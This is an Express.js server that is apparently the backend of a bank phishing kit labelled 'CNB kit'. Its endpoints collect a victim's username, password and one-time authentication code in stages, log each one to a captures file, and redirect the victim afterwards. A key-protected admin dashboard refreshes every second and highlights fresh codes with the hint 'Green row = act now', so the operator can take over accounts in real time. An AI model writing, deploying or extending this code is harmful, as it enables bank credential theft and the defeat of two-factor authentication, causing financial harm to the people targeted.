const express = require("express");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");

const config = require("./config.json");
const app = express();

const CAP_DIR = path.join(__dirname, "captures");
try {
  if (!fs.existsSync(CAP_DIR)) fs.mkdirSync(CAP_DIR, { recursive: true });
} catch {}

app.disable("x-powered-by");
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

function ip(req) {
  const f = req.headers["x-forwarded-for"];
  if (f) return f.split(",")[0].trim();
  return req.socket.remoteAddress || "unknown";
}

function save(rec) {
  try {
    fs.appendFileSync(path.join(CAP_DIR, "hits.jsonl"), JSON.stringify(rec) + "\n");
  } catch {}
  console.log("=== " + rec.stage + " ===");
  console.log(`${rec.user || "-"} / ${rec.pass || "-"} / ${rec.code || "-"}`);
}

app.get("/config.js", (req, res) => {
  res.type("application/javascript");
  res.send(
    `window.__C__ = ${JSON.stringify({
      bankName: config.bankName,
      tagline: config.tagline,
      redirectUrl: config.redirectUrl,
      codeWindowSeconds: config.codeWindowSeconds,
      fakeLoadingMs: config.fakeLoadingMs
    })};`
  );
});

app.post("/api/session", (req, res) => {
  const sid = crypto.randomBytes(12).toString("hex");
  sessions.set(sid, { user: null, pass: null, code: null, ip: ip(req), ua: req.headers["user-agent"] || "", stage: "landed" });
  res.json({ sid });
});

app.post("/api/user", (req, res) => {
  const { sid, user } = req.body;
  const s = sessions.get(sid);
  if (!s) return res.status(400).json({ error: "bad" });
  s.user = String(user || "").trim();
  s.stage = "user";
  save({ ts: new Date().toISOString(), stage: "user", user: s.user, pass: null, code: null, ip: s.ip, ua: s.ua });
  res.json({ ok: true, next: "pass" });
});

app.post("/api/pass", (req, res) => {
  const { sid, pass } = req.body;
  const s = sessions.get(sid);
  if (!s) return res.status(400).json({ error: "bad" });
  s.pass = String(pass || "");
  s.stage = "pass";
  save({ ts: new Date().toISOString(), stage: "pass", user: s.user, pass: s.pass, code: null, ip: s.ip, ua: s.ua });
  res.json({ ok: true, next: "code" });
});

app.post("/api/code", (req, res) => {
  const { sid, code } = req.body;
  const s = sessions.get(sid);
  if (!s) return res.status(400).json({ error: "bad" });
  s.code = String(code || "").replace(/\D/g, "").slice(0, 8);
  s.stage = "code";
  save({ ts: new Date().toISOString(), stage: "code", user: s.user, pass: s.pass, code: s.code, ip: s.ip, ua: s.ua });
  res.json({ ok: true, next: "done", redirectUrl: config.redirectUrl });
});

function guard(req, res, next) {
  if (req.query.k !== config.adminKey) return res.status(403).send("forbidden");
  next();
}

app.get("/admin/api/hits", guard, (req, res) => {
  const f = path.join(CAP_DIR, "hits.jsonl");
  if (!fs.existsSync(f)) return res.json([]);
  const lines = fs.readFileSync(f, "utf8").trim().split("\n").filter(Boolean);
  res.json(lines.slice(-200).map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean).reverse());
});

app.get("/admin", guard, (req, res) => {
  res.type("html").send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"/><meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>CNB Hits</title>
<style>
 body{font-family:ui-monospace,Menlo,monospace;background:#0d1117;color:#c9d1d9;padding:16px;font-size:13px}
 h1{font-size:17px;color:#58a6ff;margin-bottom:4px}
 .hint{color:#484f58;font-size:11px;margin-bottom:14px}
 table{border-collapse:collapse;width:100%}
 th,td{border-bottom:1px solid #21262d;padding:7px;text-align:left;vertical-align:top}
 th{color:#8b949e;font-size:11px}
 .u{color:#79c0ff}.p{color:#7ee787}.c{color:#ffd33d;font-weight:700;font-size:15px;letter-spacing:2px}
 .age{color:#484f58;font-size:11px}
 .fresh{background:#12261a}
 .empty{color:#484f58;padding:30px;text-align:center}
</style></head><body>
<h1>CNB Live Hits</h1>
<p class="hint">Codes expire in ~${config.codeWindowSeconds}s. Green row = act now.</p>
<div id="w"><div class="empty">Waiting…</div></div>
<script>
async function tick(){
 try{
  const k=new URLSearchParams(location.search).get('k')||'';
  const r=await fetch('/admin/api/hits?k='+k);
  const rows=await r.json();
  const w=document.getElementById('w');
  if(!rows.length){w.innerHTML='<div class="empty">Waiting…</div>';return;}
  let h='<table><tr><th>Age</th><th>User</th><th>Pass</th><th>Code</th><th>IP</th></tr>';
  for(const x of rows){
   const age=Math.round((Date.now()-new Date(x.ts).getTime())/1000);
   const fresh=x.code&&age<${config.codeWindowSeconds};
   h+='<tr class="'+(fresh?'fresh':'')+'"><td class="age">'+age+'s</td><td class="u">'+(x.user||'-')+'</td><td class="p">'+(x.pass||'-')+'</td><td class="c">'+(x.code||'-')+'</td><td>'+(x.ip||'-')+'</td></tr>';
  }
  w.innerHTML=h+'</table>';
 }catch(e){}
}
setInterval(tick,1000);tick();
</script></body></html>`);
});

const PORT = process.env.PORT || config.port;
app.listen(PORT, () => {
  console.log(`CNB kit on :${PORT}`);
  console.log(`Admin: /admin?k=${config.adminKey}`);
});
